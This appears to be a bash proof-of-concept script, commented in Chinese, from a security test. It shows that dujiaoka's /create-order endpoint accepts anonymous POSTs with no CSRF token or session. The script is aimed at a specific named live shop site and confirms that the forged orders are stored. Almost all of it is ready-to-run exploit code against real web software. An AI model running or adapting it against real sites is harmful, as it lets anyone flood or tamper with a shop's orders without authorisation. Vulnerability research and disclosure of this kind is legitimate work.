#!/usr/bin/env bash
# dujiaoka POST /create-order 未校验 CSRF _token：零会话零 token 匿名建单
# 实测目标: https://www.faka88.shop (task#47 / finding_id=544) 2026-11-13
set -u
TARGET="${1:-https://www.faka88.shop}"
GID="${2:-26}"
PAYWAY="${3:-23}"
EMAIL="${4:-a@b.c}"

echo "[*] target=$TARGET gid=$GID payway=$PAYWAY"

# 0) 取商品页，确认表单结构与合法 payway（_token 仅用于确认页面本来有 CSRF 字段）
curl -sk -c /tmp/cj.$$ "$TARGET/buy/$GID" -o /tmp/buy.$$.html
grep -oE 'name="(_token|gid|id|email|by_amount|payway)"' /tmp/buy.$$.html | sort -u
grep -oE '<option value="[0-9]+"' /tmp/buy.$$.html | head -5

# 1) 关键：不带 Cookie、不带 _token 直接建单
echo "[*] anonymous POST /create-order (no cookie, no _token)"
curl -sk -D /tmp/hdr.$$ -o /tmp/body.$$ -X POST "$TARGET/create-order" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data "gid=$GID&id=$GID&email=$EMAIL&by_amount=1&payway=$PAYWAY"

echo "---- response headers ----"
cat /tmp/hdr.$$
echo "---- order_sn ----"
grep -oE '/bill/[A-Z0-9]{16}' /tmp/hdr.$$ /tmp/body.$$ | sort -u
# 判据: HTTP/2 302 + Location: /bill/<16位order_sn>?id=<gid>
#       body 含 meta refresh 指向同一 /bill/<order_sn>

# 2) 回读确认单据真实落库（订单待支付/已过期页均算建单成功）
SN=$(grep -ohE '/bill/[A-Z0-9]{16}' /tmp/hdr.$$ /tmp/body.$$ | head -1 | sed 's#/bill/##')
if [ -n "${SN:-}" ]; then
  echo "[+] order_sn=$SN"
  curl -sk -o /tmp/bill.$$ -w '[bill] %{http_code} %{size_download}\n' "$TARGET/bill/$SN"
  grep -oE '订单已过期|订单待支付|待支付|请重新下单|订单详情' /tmp/bill.$$ | sort -u
fi

rm -f /tmp/cj.$$ /tmp/buy.$$.html /tmp/hdr.$$ /tmp/body.$$ /tmp/bill.$$